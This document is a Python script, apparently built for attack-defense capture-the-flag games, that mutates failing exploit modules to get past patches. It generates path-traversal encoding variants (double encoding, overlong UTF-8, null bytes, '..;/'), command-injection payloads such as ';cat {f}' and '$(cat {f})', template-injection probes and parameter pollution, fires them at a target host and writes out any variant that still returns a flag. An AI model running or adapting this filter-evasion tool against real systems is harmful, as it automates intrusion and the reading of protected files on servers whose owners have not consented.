#!/usr/bin/env python3
"""
mutate.py — when a module stops landing, mutate it instead of burying it.

The usual reason an exploit stops working mid-event is not that the bug was imaginary: someone
patched the hole you were walking through, and they patched the *string they saw in a writeup*.
Encodings, path normalisation and parameter tricks are exactly what those patches miss.

    python3 mutate.py <exploit.py> --at 127.0.0.1 --port 5001
    python3 mutate.py --failed --at 10.60.3.1          # every module the gate dropped
    python3 mutate.py <exploit.py> --list              # show mutants, fire nothing

It reads the module's own request (`PATH`, `PORT`), generates spelling variants of the path,
fires each one, and emits a new module for any mutant that still returns a flag. Auth blocks in
the original are preserved because the mutant is the original file with one line replaced.

Everything it fires is aimed at the host you name — at game time, an IP from enemy_ips().
"""
import os, re, sys, ast, socket, argparse, importlib.util, urllib.parse

DIR = os.path.dirname(os.path.realpath(__file__))
sys.path.insert(0, DIR)
import cfg
config = cfg.config

try:
    FLAG_RE = re.compile(config.FLAG_REGEX)
except Exception:
    FLAG_RE = re.compile(r"[A-Z0-9]{31}=")

PATH_RE = re.compile(r"^\s*(?:PATH|path) = (.*)$", re.M)
WRITE_RE = re.compile(r"^(\s*)(PATH|path) = (.*)$", re.M)
PORT_RE = re.compile(r"^PORT = (\d+)$", re.M)
LOGIN_RE = re.compile(r"^LOGIN_PATH = (.*)$", re.M)


def module_request(path):
    """Pull the request back out of an emitted module. These are our own templates, so this
    is reading a known format, not parsing arbitrary Python."""
    try:
        src = open(path).read()
    except Exception:
        return None
    m = PATH_RE.search(src)
    p = PORT_RE.search(src)
    if not m or not p:
        return None
    try:
        req = ast.literal_eval(m.group(1).strip())
    except Exception:
        return None
    return {"src": src, "path": req, "port": int(p.group(1))}


# ── mutation operators ───────────────────────────────────────────────────────
def _value_variants(v):
    """Spellings of one traversal value. Ordered cheap-first; the list is deliberately short
    so a full mutation pass costs less than a tick."""
    yield "raw", v
    yield "lower-encode", v.replace("/", "%2f")
    yield "upper-encode", v.replace("/", "%2F")
    yield "double-encode", v.replace("/", "%252f")
    yield "dot-encode", v.replace("..", "%2e%2e")
    yield "dot+slash-encode", v.replace("..", "%2e%2e").replace("/", "%2f")
    yield "slash-then-dot", v.replace("../", "..%2f").replace("/", "/")
    yield "leading-dot-slash", "./" + v
    yield "quad-dot", v.replace("../", "....//")
    yield "semicolon", v.replace("../", "..;/")
    yield "slash-dot", v.replace("../", ".%2e/")
    yield "overlong", v.replace("../", "..%c0%af")
    yield "null-byte", v + "%00"
    yield "trailing-slash", v.rstrip("/") + "/"
    yield "double-slash", v.replace("/", "//")


SEED_VALUES = ["../flag.txt", "../../flag.txt", "../../../flag.txt", "..%2fflag.txt",
               "/flag", "/flag.txt", "flag.txt", "0", "1", "2", "admin", ""]


def seed_variants(path):
    """Mutation for an OBSERVED request (the checker's traffic, a captured recipe). Keep the
    route — it is known-good — and replace the value with the things that find bugs."""
    out = [("original", path)]
    if "?" in path:
        base, qs = path.split("?", 1)
        for kv in qs.split("&"):
            if "=" not in kv:
                continue
            k = kv.split("=", 1)[0]
            for v in SEED_VALUES:
                out.append((f"{k}={v[:14]}", f"{base}?{k}={v}"))
            for enc in ("%2f", "%2F"):
                out.append((f"{k}=encoded", f"{base}?{k}=" + v.replace("/", enc)))
    else:
        for n in range(0, 6):
            out.append((f"id={n}", re.sub(r"\d+", str(n), path, count=1)))
        out.append(("trailing", path.rstrip("/") + "/"))
    seen, uniq = set(), []
    for label, p in out:
        if p in seen:
            continue
        seen.add(p); uniq.append((label, p))
    return uniq


CMDI_TEMPLATES = [";cat {f}", "|cat {f}", "$(cat {f})", "`cat {f}`",
                  "&&cat {f}", "%0acat {f}", ";cat${{IFS}}{f}", "|cat${{IFS}}{f}"]
SSTI_TEMPLATES = ["{{{{7*7}}}}", "${{7*7}}", "#{{7*7}}", "<%=7*7%>", "{{{{7*7}}}}"]


def class_variants(path):
    """Swap the PAYLOAD CLASS, not just its encoding. A patch that blocks `;` and `|` is not
    defeated by re-encoding `;` — it is defeated by `$(cat …)`. Without this, healing only
    works for traversal."""
    out = []
    low = path.lower()
    # command injection: replace the separator/command, keep the target file
    if any(k in low for k in (";cat", "|cat", "$(cat", "`cat", "cat%20", "cat+")):
        m = re.search(r"(?:;|\||\$\(|`|&&|%0a)\s*cat(?:\$\{IFS\})?\s*([^&\s]+)", path)
        target = m.group(1) if m else "flag.txt"
        base = path.split("?")[0]
        if "?" in path:
            pre = path.split("?", 1)[1].split("=", 1)[0]
            for t in CMDI_TEMPLATES:
                v = t.format(f=target)
                out.append((f"cmdi {v[:12]}", f"{base}?{pre}=" + urllib.parse.quote(v, safe="")))
    # template injection: swap the engine's delimiters
    if "{{" in path or "%7b%7b" in low:
        base = path.split("?")[0]
        if "?" in path:
            pre = path.split("?", 1)[1].split("=", 1)[0]
            for t in SSTI_TEMPLATES:
                out.append((f"ssti {t[:10]}", f"{base}?{pre}=" + urllib.parse.quote(t, safe="")))
    return out


def path_variants(path):
    """Every spelling of the whole request path that keeps the same shape."""
    out = []
    if "?" in path:
        base, qs = path.split("?", 1)
        parts = qs.split("&")
        for i, kv in enumerate(parts):
            if "=" not in kv:
                continue
            k, v = kv.split("=", 1)
            for label, nv in _value_variants(v):
                if nv == v:
                    continue
                newparts = list(parts)
                newparts[i] = f"{k}={nv}"
                out.append((f"{label}", base + "?" + "&".join(newparts)))
        # parameter pollution: the same name twice, first one blocked, second one helpful
        for label, nv in _value_variants(v):
            if nv != v:
                out.append((f"pollute-{label}", base + "?" + qs + f"&{k}={nv}"))
    else:
        for label, nv in _value_variants(path):
            if nv != path:
                out.append((label, nv))
    # a few structural variants that ignore the query entirely
    out.append(("double-slash-root", "//" + path.lstrip("/")))
    out.append(("dot-segment", re.sub(r"/", "/./", path, count=1)))
    out.append(("upper-path", path.upper() if path.isalpha() else path))
    out.extend(class_variants(path))
    seen, uniq = set(), []
    for label, p in out:
        if p in seen:
            continue
        seen.add(p); uniq.append((label, p))
    return uniq


# ── fire ────────────────────────────────────────────────────────────────────
def http(host, port, path, timeout=4.0):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        s.sendall((f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
                   f"User-Agent: mutate\r\nConnection: close\r\n\r\n").encode("latin-1", "replace"))
        buf = b""
        while len(buf) < 262144:
            d = s.recv(8192)
            if not d:
                break
            buf += d
        s.close()
        return buf.decode("latin-1", errors="replace")
    except Exception:
        return ""


def try_mutants(req, host, port, verbose=True):
    wins, tried = [], 0
    for label, p in path_variants(req["path"]):
        tried += 1
        body = http(host, port, p)
        if not body:
            continue
        if FLAG_RE.search(body):
            if verbose:
                print(f"  ✓ {label:18} {p}")
            wins.append((label, p))
    return wins, tried


def emit_mutant(req, label, path, outdir):
    os.makedirs(outdir, exist_ok=True)      # `--out newdir` used to crash on the first write
    src = req["src"]
    # keep both the indentation and the variable name: the function body still says {path}
    out_src = WRITE_RE.sub(lambda m: f"{m.group(1)}{m.group(2)} = {path!r}", src, count=1)
    base = os.path.splitext(os.path.basename(req.get("name", "module")))[0]
    name = re.sub(r"[^\w.]", "_", f"{base}_mut_{label}.py")
    dest = os.path.join(outdir, name)
    with open(dest, "w") as f:
        f.write(out_src)
    os.chmod(dest, 0o755)
    return dest


def failed_modules():
    """Modules the validate gate dropped, from the last self-oracle run."""
    import json
    try:
        with open(os.path.join(cfg.STATE_DIR, "validation.json")) as f:
            v = json.load(f)
    except Exception:
        return []
    out = []
    for name, r in v.get("results", {}).items():
        if r.get("status") in ("EMPTY", "ERROR", "TIMEOUT"):
            p = os.path.join(DIR, "exploits", name)
            if os.path.exists(p):
                out.append(p)
    return out


def main():
    ap = argparse.ArgumentParser(description="mutate a dead exploit until it works again")
    ap.add_argument("module", nargs="?", help="path to an exploit module")
    ap.add_argument("--failed", action="store_true", help="mutate every module the gate dropped")
    ap.add_argument("--at", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=0, help="override the module's port")
    ap.add_argument("--list", action="store_true", help="print mutants, fire nothing")
    ap.add_argument("--seeds", default="", help="JSON list of observed requests: [{method,path}] or [\"path\"]")
    ap.add_argument("--from-recipes", default="", help="pull seed URIs from a replay recipes.json")
    ap.add_argument("--out", default=os.path.join(DIR, "exploits"))
    a = ap.parse_args()

    if a.seeds or a.from_recipes:
        seeds = []
        if a.seeds:
            import json as _j
            raw = _j.load(open(a.seeds))
            for x in raw:
                seeds.append(x["path"] if isinstance(x, dict) else str(x))
        if a.from_recipes:
            import json as _j
            for r in _j.load(open(a.from_recipes)).values():
                if r.get("uri"):
                    seeds.append(r["uri"])
        print(f"[seeds] {len(seeds)} observed request(s) -> {a.at}:{a.port}")
        won = 0
        for seed in dict.fromkeys(seeds):
            for label, p in seed_variants(seed):
                body = http(a.at, a.port or 80, p)
                if body and FLAG_RE.search(body):
                    print(f"  ✓ {label:16} {p}")
                    won += 1
                    break
        print(f"[seeds] {won}/{len(set(seeds))} seed(s) produced a flag")
        return 0 if won else 1

    mods = ([a.module] if a.module else []) + (failed_modules() if a.failed else [])
    mods = [m for m in dict.fromkeys(mods) if m]
    if not mods:
        print("nothing to mutate — pass a module, or run validate so the gate has a list")
        return 2

    total_wins = 0
    for mod in mods:
        req = module_request(mod)
        if not req:
            print(f"  skip {os.path.basename(mod)}: no PATH/PORT to mutate")
            continue
        req["name"] = mod
        port = a.port or req["port"]
        print(f"\n[{os.path.basename(mod)}] {req['path']}  ->  {a.at}:{port}")
        if a.list:
            for label, p in path_variants(req["path"]):
                print(f"  {label:18} {p}")
            continue
        wins, tried = try_mutants(req, a.at, port)
        print(f"  {tried} mutant(s) fired, {len(wins)} landed")
        for label, p in wins[:3]:
            dest = emit_mutant(req, label, p, a.out)
            print(f"  wrote {os.path.relpath(dest, DIR)}")
            total_wins += 1
            break          # one working spelling per module is enough
    if total_wins:
        print(f"\n  {total_wins} mutant module(s) written — prove them: validate")
    return 0 if total_wins else 1


if __name__ == "__main__":
    sys.exit(main())
